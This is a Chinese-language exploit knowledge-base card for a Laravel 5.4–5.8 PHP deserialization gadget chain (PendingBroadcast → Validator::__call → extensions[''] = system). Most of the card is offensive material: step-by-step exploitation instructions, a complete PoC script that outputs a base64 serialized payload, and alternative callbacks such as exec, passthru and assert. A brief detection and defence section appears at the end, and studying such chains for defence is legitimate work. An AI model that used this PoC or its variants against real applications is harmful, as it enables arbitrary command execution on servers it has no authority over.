---
id: web-php-deserialization-laravel54-pendingbroadcast-validator-extensions-call-rce
title: Laravel 5.4 POP 链：PendingBroadcast::__destruct → Validator::__call 空规则名 extensions 空键回调 system → call_user_func_array 执行命令
type: scenario
domain: web
path: web/php/deserialization
technique: laravel54-pendingbroadcast-validator-extensions-call
tags:
- php
- laravel
- deserialization
- pop-chain
- validator
- call-user-func
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: laravel 5.4-5.8（原文标注 4 条链在 5.4-5.8 测试均可打通）
verification:
  verified_by: verifier-V919
  verified_at: '2026-11-17T18:45:17+08:00'
  notes: '已对照原文全文与提取员所读 8 张关键图（03、15-21）核对：PendingBroadcast::__destruct→$events->dispatch($event)、Validator::__call 的 Str::snake(substr($method,8)) 空规则名（调试截图 $rule: ""）、callExtension 取 extensions[''''] 后 is_callable→call_user_func_array，以及 PoC 与弹计算器截图均与卡一致；『dispatch 恰好 8 字符』推导成立。affected_versions『laravel 5.4-5.8』来自原文结尾（原文仅测试这几个版本），卡已注明。dedup 前三个 likely_duplicate 均为同入口不同中间层/sink 的既有卡（Manager customCreators、Events listeners、5.1 ObjectStateToken+EvalLoader），dedup_review 成立；dup-scan 未涉及。按 extractor notes 其余 31 图未重复读取。未验证点：PoC 未复跑。'
url: /docs/web/php/deserialization/web-php-deserialization-laravel54-pendingbroadcast-validator-extensions-call-rce/
draft: false
kb_aliases:
- Laravel 5.4 Validator 链
- Validator __call extensions
- PendingBroadcast Validator
- extensions 空键 system
- Laravel POP 链 Validator
---

## 一句话结论

Laravel 5.4 的 `PendingBroadcast::__destruct()` 执行 `$this->events->dispatch($this->event)`；把 `events` 设为 `Illuminate\Validation\Validator` 时，未定义的 `dispatch` 进入 `Validator::__call`，它用 `Str::snake(substr($method, 8))` 取规则名——`dispatch` 恰好 8 个字符，截取结果为空字符串，于是 `extensions['']` 被当作回调执行 `call_user_func_array($callback, $parameters)`。把 `extensions['']` 设为 `system`、事件设为命令，即可在反序列化析构阶段执行任意系统命令。

## 原理

- **入口**：`Illuminate\Broadcasting\PendingBroadcast::__destruct()` 只有 `$this->events->dispatch($this->event);`，两个属性都由反序列化控制。
- **__call 规则名推导**：`Validator::__call($method, $parameters)` 首先计算 `$rule = Str::snake(substr($method, 8));`。取方法名前 8 个字符之后的部分：动态规则方法约定为 `validateFoo`（`validate` 恰好 8 个字符），`Foo` 再转 snake_case 得到规则名。这里方法名是 `dispatch`（同为 8 个字符），`substr('dispatch', 8)` 为空串，`Str::snake('')` 仍为空串，因此 `$rule = ''`。
- **回调执行**：当 `isset($this->extensions[''])` 成立时进入 `callExtension('', $parameters)`；该方法取 `$callback = $this->extensions['']`，若 `is_callable($callback)` 为真则 `return call_user_func_array($callback, $parameters);`。参数数组就是 `__call` 收到的 `$parameters`，即 `[$this->event]`。
- **sink**：把 `extensions['']` 设为字符串 `system`、`event` 设为命令串，最终等价于 `system('<命令>')`。由于 `dispatch` 的返回值（system 的返回）之后没有进一步的类型约束，命令执行不受影响。
- **为什么成立**：Validator 的动态规则扩展本意是让业务注册 `extensions[规则名] = callable`；反序列化把扩展表和参数都变成可控属性，`__call` 把任意未定义方法映射到扩展回调。空字符串键是一个合法数组键，`isset` 成立。
- **版本**：原文在 Laravel 5.4.30 复现，并说明同文 4 条链在 Laravel 5.4–5.8（原文仅测试这几个版本）均可打通；不同小版本中 `Validator::__call` 的 `substr($method, 8)` 逻辑一致时可用。

## 触发条件

- 目标为 Laravel 5.4–5.8（原文测试区间），存在攻击者可控的 `unserialize()` 入口（cookie/session、队列载荷、缓存等）；
- `Illuminate\Broadcasting\PendingBroadcast` 与 `Illuminate\Validation\Validator` 可自动加载；
- `system` 等可调用函数未被 `disable_functions` 禁用；
- 反序列化入口未使用 `allowed_classes` 白名单。

## 利用步骤

1. 构造 `PendingBroadcast`：`events = new Validator()`，`event = '<命令>'`；
2. 设置 `Validator::$extensions = ['' => 'system']`；
3. `serialize()` 后按入口编码（示例为 base64）提交；
4. 对象析构时依次执行 `dispatch()` → `Validator::__call('dispatch', ['<命令>'])` → `callExtension('', [...])` → `call_user_func_array('system', ['<命令>'])`；
5. 观察命令副作用（计算器、DNS、文件等）。

## PoC

```php
<?php
namespace Illuminate\Broadcasting
{
    use Illuminate\Validation\Validator;
    class PendingBroadcast
    {
        protected $events;
        protected $event;
        public function __construct($cmd)
        {
            $this->events = new Validator();
            $this->event = $cmd;
        }
    }
    echo base64_encode(serialize(new PendingBroadcast($argv[1])));
}

namespace Illuminate\Validation
{
    class Validator
    {
        public $extensions = ['' => 'system'];
    }
}
```

运行 `php poc.php calc` 生成序列化串，提交到 `unserialize()` 入口；析构阶段弹出计算器。

## 变体与关联

- 回调可换成任意可调用值：`system`、`exec`、`passthru`、`assert`（老版本）、`[对象,'方法']` 等；参数固定为事件字符串单元素数组。
- 同类 `Validator::__call` 的另一条利用：`extensions['y'] = '类名@方法'` 走 `callClassBasedExtension`，配合 `Faker\DefaultGenerator` 与 Mockery `EvalLoader` 实现 eval，见 `web-php-deserialization-laravel51-objectstatetoken-validator-evalloader-eval`（Laravel 5.1 入口不同、sink 为 eval）。
- 同一入口 `PendingBroadcast::__destruct → dispatch()` 的其他链：`web-php-deserialization-laravel54-pendingbroadcast-manager-customcreators-rce`（Support\Manager 驱动工厂）、`web-php-deserialization-laravel54-pendingbroadcast-events-dispatcher-listener-rce`（Events\Dispatcher listeners）、`web-php-deserialization-laravel54-pendingbroadcast-bus-dispatcher-evalloader-eval`（Bus\Dispatcher queueResolver + EvalLoader），可按目标 classpath 与版本选择。
- Faker\Generator::__call 的 `formatters['dispatch']` 路线在部分 5.4.x 版本被裁剪/受 wakeup 限制，见 `web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass`。

## 检测与防御

- 检测：反序列化数据中出现 `Illuminate\Broadcasting\PendingBroadcast`、`Illuminate\Validation\Validator` 类名与 `extensions` 属性，且扩展表键为空字符串；响应/日志出现 `Validator::__call` 调用栈与 `call_user_func_array`；Web 进程派生异常子进程。
- 防御：不可信输入禁止 `unserialize()`，必须用时设置 `allowed_classes` 白名单；升级 Laravel 到修复版本（官方对不可信序列化输入始终视为不安全）；禁用危险函数；对上传/会话/队列载荷做完整性签名与类型校验。
